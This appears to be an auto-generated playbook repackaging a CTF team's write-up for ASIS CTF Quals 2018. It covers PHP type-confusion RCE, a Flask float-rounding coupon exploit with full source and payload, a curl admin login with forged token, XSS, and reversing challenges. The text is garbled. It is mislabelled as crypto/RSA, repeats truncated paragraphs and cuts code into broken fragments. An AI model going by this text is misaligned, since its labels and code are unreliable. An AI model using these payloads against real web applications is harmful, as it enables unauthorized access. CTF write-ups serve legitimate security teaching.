# ASIS CTF Quals 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1A0DEFBE2DDEEFD9`
> Repository: balsn/ctf_writeup
> Original path: 20180429-asisctfquals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180429-asisctfquals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20180429 Asisctfquals
**Difficulty:** 

## Description

The challenge is related to PHP code review. The page will show the error message. All we have to do is bypass the error :) Next, we are redirected to http://{target_ip}:8080/another/index.php?source . Also note that the server uses PHP/5.5.9-1ubuntu4.14. Then I got stuck here for DAYS. After a few tries, I think it's impossible to bypass ===. However, that's not the case in PHP 5.5.9 due to this bug. Just send a big index, and it will be casted to int. Overflow! The rest is simple. No need to guess the content in oshit.php. Use system to RCE. Postscript: 1. The bug seems to be famous(infamous) in 2015,2016 PHP CTFs. You can Google the link or bug id and you'll find lots of challenges rela

## Concept

The challenge is related to PHP code review. The page will show the error message. All we have to do is bypass the error :) Next, we are redirected to http://{target_ip}:8080/another/index.php?source . Also note that the server uses PHP/5.5.9-1ubuntu4.14. Then I got stuck here for DAYS. After a few tries, I think it's impossible to bypass ===. However, that's not the case in PHP 5.5.9 due to this bug. Just send a big index, and it will be casted to int. Overflow! The rest is simple. No need to guess the content in oshit.php. Use system to RCE. Postscript: 1. The bug seems to be famous(infamous) in 2015,2016 PHP CTFs. You can Google the link or bug id and you'll find lots of challenges rela

## Objective

Reproduce the documented solution for ASIS CTF Quals 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nice code (unsolved, written by bookgin)
- Nice code (unsolved, written by bookgin) (command 2)
- Bug Flag (bookgin, sces60107)
- Bug Flag (bookgin, sces60107) (command 2)

## Tools

sqlmap, curl, python, pwntools, gdb, strings, file, binwalk, zsteg, ida, dig, pycryptodome, sage

## Phases

### exploitation: Nice code (unsolved, written by bookgin)

The challenge is related to PHP code review. The page will show the error message. All we have to do is bypass the error :) Next, we are redirected to http://{target_ip}:8080/another/index.php?source . Also note that the server uses PHP/5.5.9-1ubuntu4.14. Then I got stuck here for DAYS. After a few tries, I think it's impossible to bypass ===. However, that's not the case in PHP 5.5.9 due to this bug. Just send a big index, and it will be casted to int. Overflow! The rest is simple. No need to

Documented artifact:
# substr($URL, -10) !== '/index.php'
http://{target_ip}:8080/admin/index.php
# $URL == '/admin/index.php'
http://{target_ip}:8080/admin/index.php/index.php

**Expected:** show the error message.

### exploitation: Nice code (unsolved, written by bookgin) (command 2)

The challenge is related to PHP code review. The page will show the error message. All we have to do is bypass the error :) Next, we are redirected to http://{target_ip}:8080/another/index.php?source . Also note that the server uses PHP/5.5.9-1ubuntu4.14. Then I got stuck here for DAYS. After a few tries, I think it's impossible to bypass ===. However, that's not the case in PHP 5.5.9 due to this bug. Just send a big index, and it will be casted to int. Overflow! The rest is simple. No need to

```php
$_v){
        if($_k_o == $k_Jk){
            $f = 1;
        }
        if($f && strlen($__dgi)>17 && $_p == 3){
            $k_Jk($_v,$_k_o); //my shell :)
        }
        $_p++;
    }
}else{    
    echo "noob!";
}
```

**Expected:** show the error message.

### flag_recovery: Bug Flag (bookgin, sces60107)

Get source code by LFI http://{target_ip}/image?name=app.py. It's Python2 + Flask. The first thought comes to my mind is race condition. We can send 2 requests to manipulate the session variables. However, manipulating credit leads to nothing, because it's not dependent on executing orders. Manipulating coupons is useless, neither. Why bother using a coupon twice? Just create another session. Then I start to dig if there is any logical error. The objective is to make the credit >= 0 when buyin

```python
from flask import Flask, Response, render_template, session, request, jsonify

app = Flask(__name__)
app.secret_key = open('private/secret.txt').read()

flags = {
	'fake1': {
		'price': 125,
		'coupons': ['fL@__g'],
		'data': '<REDACTED_FLAG>'
	},
	'fake2': {
		'price': 290,
		'coupons': ['fL@__g'],
		'data': '<REDACTED_FLAG>'
	},
	'asis': {
		'price': 110,
		'coupons': [],
		'data': open('private/flag.txt').read()
	}
}

@app.route('/')
def main():
	if session.get('credit') == None:
		session['credit'] = 0
		session['coupons'] = []
	return render_template('index.html', credit = session['credit'])
	#return 'Hello World!Your Credit is {}Used Coupons is {}'.format(session.get('credit'), session.get('coupons'))

@app.route('/image')
def resouce():
	image_name = request.args.get('name')
	if '/' in image_name or '..' in image_name or 'private' in image_name:
		return 'Access Denied'
	return Response(open(image_name).read(), mimetype='image/png')

@app.route('/pay', methods=['POST'])
def pay():
	data = request.get_json()
	card = data['card']
	coupon = data['coupon']
	if coupon.replace('=','') in session.get('coupons'):
		return jsonify({'result': 'the coupon is already used'})
	for flag in card:
		if flag['count'] <= 0:
			return jsonify({'result':'item count must be greater than zero'})
	discount = 0
	for flag in card:
                if coupon.decode('base64').strip() in flags[flag['name']]['coupons']:
			discount += flag['count'] * flags[flag['name']]['price']
	credit = session.get('credit') + discount
	for flag in card:
		credit -= flag['count'] * flags[flag['name']]['price']
	if credit < 0:
		result = {'result': 'your credit not enough'}
	else:
		result = {'result': 'pay success'}
		result_data = []
		for flag in card:
			result_data.append({'flag': flag['name'], 'data': flags[flag['name']]['data']})
		result['data'] = result_data
		session['credit'] = credit
		session['coupons'].append(coupon.replace('=',''))
	return jsonify(result)

if __name__ == '__main__':
	app.run(host='0.0.0.0', port=80)
```

**Expected:** {"card":[{"name":"fake1","count":1.335},{"name":"fake2","count":0.334},{"name":"asis","count":0.0000000000000000000000000001}],"coupon":"ZkxAX19n"}

### flag_recovery: Bug Flag (bookgin, sces60107) (command 2)

Get source code by LFI http://{target_ip}/image?name=app.py. It's Python2 + Flask. The first thought comes to my mind is race condition. We can send 2 requests to manipulate the session variables. However, manipulating credit leads to nothing, because it's not dependent on executing orders. Manipulating coupons is useless, neither. Why bother using a coupon twice? Just create another session. Then I start to dig if there is any logical error. The objective is to make the credit >= 0 when buyin

```python
Python 2.7.14 (default, Jan  5 2018, 10:41:29) 
[GCC 7.2.1 20171224] on linux2
Type "help", "copyright", "credits" or "license" for more information.
>>> 1.335 * 125 + 0.334 * 290 - 1.335 * 125 - 0.334 * 290
1.4210854715202004e-14
```

**Expected:** {"card":[{"name":"fake1","count":1.335},{"name":"fake2","count":0.334},{"name":"asis","count":0.0000000000000000000000000001}],"coupon":"ZkxAX19n"}

### exploitation: Personal Website (solved by sasdf, bookgin, sces60107, written by bookgin)

Firstly dive into http://{target_ip}:5000/site.js. There are 4 interesting pages: admin_area get/title/1 get/text/1 get/image/1 The admin_area requires an authorization_token in the header, and the page will check the token. If it's incorrect, an error occurs Authorization Failed. Let's fuzz the three get APIs. The title, text seem not injectable and only parse integer until encountering an invalid character. However, image is injectable. The get/image/0+1 is equal to get/image/1. Even get/im

```bash
curl 'http://{target_ip}:5000/admin_area' -H "authorization_token:`echo -n 'se3cr3t|administrator|H4rdP@ssw0rd?' | md5sum | cut
-f1 -d' '`"
```

**Expected:** {"_id":{"str":"5ae63ae0a86f623c83fecfb3"},"id":1,"method":"post_data","format":"username=[username]&password=<REDACTED_SECRET>","activate":"false"}
{"_id":{"str":"5ae63ae0a86f623c83fecfb4"},"id":2,"method":"header","format":"md5(se3cr3t|[username]|[password])","activate":"true"}

{"_id":{"str":"5ae63ae0a86f623c83fecfb1"},"id":1,"username":"administrator","password":"H4rdP@ssw0rd?"}

**Fallback:** If it's incorrect, an error occurs Authorization Failed.

### exploitation: Sharp eyes (unsolved, written by bookgin, special thanks to @herrera)

The incorrect account/password in the login page will redirect to error/1. Missing either account or password parameter redirects to error/2. The source HTML of error/1. If the URL is error/hello, the js part becomes var user = 'hello';. Addtionally, some characters <>", are filtered, but it's imple to bypass using single quotes and semicolons. It's obvious that we have to somehow make the admin trigger this XSS, but how? I guess the admin will read the log in the server, but after a few tries,

Documented artifact:

  
    
    	

var user = '1';Invalid credentials were given.

**Expected:** returns the content but the status code is 500.

### analysis: Warm up (sces60107)

This is a warm up challenge. They give you a C file like this. You can compile the code. But when executing the binary, it just hanging there. So the first step is to understand this code. It look likes you need to beautify this code. You can count on online tools, but I do this with myself. And I found out there is a useless function l which seems to waste lots of time. I just deleted that function in the code and compile the code again. Eventualy, I got the flag and the first blood. The flag i

```c
#define M 37
#define	q (2+M/M)
#define	v (q/q)
#define	ef ((v+q)/2)
#define	f (q-v-ef)
#define k (8-ef)
struct b{int64_t y[13];}S;int m=1811939329,N=1,t[1>v)+(k>v)/k-ef>ef)))*q-v,(f>ef)|j)-v+ef-q+v),(z(j&(b>(ef>k|q>v)*q*z(k-v)+z(ef>ef|k>>ef|v|k)*(ef>>v)*q,(ef>q>q)&y-f)-(ef>k*ef))%ef>q>v>ef)/ef%z(k>v>v,(z(ef|y&j|k)%q|j+ef>q)&k>q)|(k<<k))/ef-(ef<<(v*q+ef))-(k<<q)+z(k)-q};while(j--){putchar(x[M-v-j]);}printf(" From ASIS With Love <3\n");return 0;}
```

### analysis: baby C (sces60107)

This challenge give you a obfuscated binary. It is obvious that they use movfuscator. It's not easy to reverse such obfuscated binary directly. You will need the help of qira or gdb. And I choose the former. But it's still difficult to trace the program flow. After a while, I notice that there is strncmp in this binary. I utilized qira to trace the program and realized that part of code is doing strncmp(input[3:],"m0vfu3c4t0r!",0xc) Well, the hint tell us flag is <REDACTED_FLAG> Now we ju

Documented artifact:
...
.text:08049557                 mov     eax, off_83F6170[edx*4]
.text:0804955E                 mov     edx, dword_81F6110
.text:08049564                 mov     [eax], edx
.text:08049566                 mov     esp, off_83F6130
.text:0804956C                 mov     dword_85F61C4, offset strncmp_plt
.text:08049576                 mov     eax, dword_83F6158
.text:0804957B                 mov     eax, off_85F61C8[eax*4]
.text:08049582                 mov     eax, [eax]
...

### analysis: baby C (sces60107) (command 2)

This challenge give you a obfuscated binary. It is obvious that they use movfuscator. It's not easy to reverse such obfuscated binary directly. You will need the help of qira or gdb. And I choose the former. But it's still difficult to trace the program flow. After a while, I notice that there is strncmp in this binary. I utilized qira to trace the program and realized that part of code is doing strncmp(input[3:],"m0vfu3c4t0r!",0xc) Well, the hint tell us flag is <REDACTED_FLAG> Now we ju

Documented artifact:
...
.text:080498C8                 mov     dl, byte ptr dword_804D050
.text:080498CE                 mov     edx, dword_81F5B70[edx*4]
.text:080498D5                 mov     dword_804D05C, edx
.text:080498DB                 mov     dword_804D058, 'A'
.text:080498E5                 mov     eax, dword_804D05C
.text:080498EA                 mov     edx, dword_804D058
.text:080498F0                 mov     ecx, 8804B21Ch
...

### analysis: baby C (sces60107) (command 3)

This challenge give you a obfuscated binary. It is obvious that they use movfuscator. It's not easy to reverse such obfuscated binary directly. You will need the help of qira or gdb. And I choose the former. But it's still difficult to trace the program flow. After a while, I notice that there is strncmp in this binary. I utilized qira to trace the program and realized that part of code is doing strncmp(input[3:],"m0vfu3c4t0r!",0xc) Well, the hint tell us flag is <REDACTED_FLAG> Now we ju

Documented artifact:
...
.text:08049BED                 mov     edx, 0
.text:08049BF2                 mov     dl, byte ptr dword_804D050
.text:08049BF8                 mov     edx, dword_81F5B70[edx*4]
.text:08049BFF                 mov     dword_804D05C, edx
.text:08049C05                 mov     dword_804D058, 'h'
.text:08049C0F                 mov     eax, dword_804D05C
.text:08049C14                 mov     edx, dword_804D058
.text:08049C1A                 mov     ecx, 8804B21Ch
...
.text:08049F17                 mov     edx, 0
.text:08049F1C                 mov     dl, byte ptr dword_804D050
.text:08049F22                 mov     edx, dword_81F5B70[edx*4]
.text:08049F29                 mov     dword_804D05C, edx
.text:08049F2F                 mov     dword_804D058, '_'
.text:08049F39                 mov     eax, dword_804D05C
.text:08049F3E                 mov     edx, dword_804D058
.text:08049F44                 mov     ecx, 8804B21Ch
...

### analysis: Echo (sces60107)

You will be given a binary in this challenge. Just try to execute it. Well, you only get some error message. After using some decompile tool I found this. It seems like you should put GIVEMEFLAG in the first argument. Well it just echo what you input. But sub_970 seems interesting. I used gdb to catch return value. Then I found this function return a string array [>-]>+[>>>>>+>>[>>-]>>+[>>>>>>+>>>[>>>-]>>>+[>>>>>>>+>>>>[>>>>-]>>>>+[>>>>>>>>+>[>-]>+[>>>>>>>>>+>>[>>-]>>+[>>>>>>>>>>+>>>[>>>-]>>>+[>

```bash
./Echo
Missing argument
./Echo blabla
Error opening blabla!
```

**Expected:** return value.

### analysis: Echo (sces60107) (command 2)

You will be given a binary in this challenge. Just try to execute it. Well, you only get some error message. After using some decompile tool I found this. It seems like you should put GIVEMEFLAG in the first argument. Well it just echo what you input. But sub_970 seems interesting. I used gdb to catch return value. Then I found this function return a string array [>-]>+[>>>>>+>>[>>-]>>+[>>>>>>+>>>[>>>-]>>>+[>>>>>>>+>>>>[>>>>-]>>>>+[>>>>>>>>+>[>-]>+[>>>>>>>>>+>>[>>-]>>+[>>>>>>>>>>+>>>[>>>-]>>>+[>

Documented artifact:
if ( v9 <= 1 )
  {
    fwrite("Missing argument\n", 1uLL, 0x11uLL, stderr);
    exit(1);
  }
  if ( !strncmp(*(const char **)(a2 + 8), "GIVEMEFLAG", 0xAuLL) )
  {
    v46 = (signed int)sub_970(v49);
  }

**Expected:** return value.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180429-asisctfquals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180429-asisctfquals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
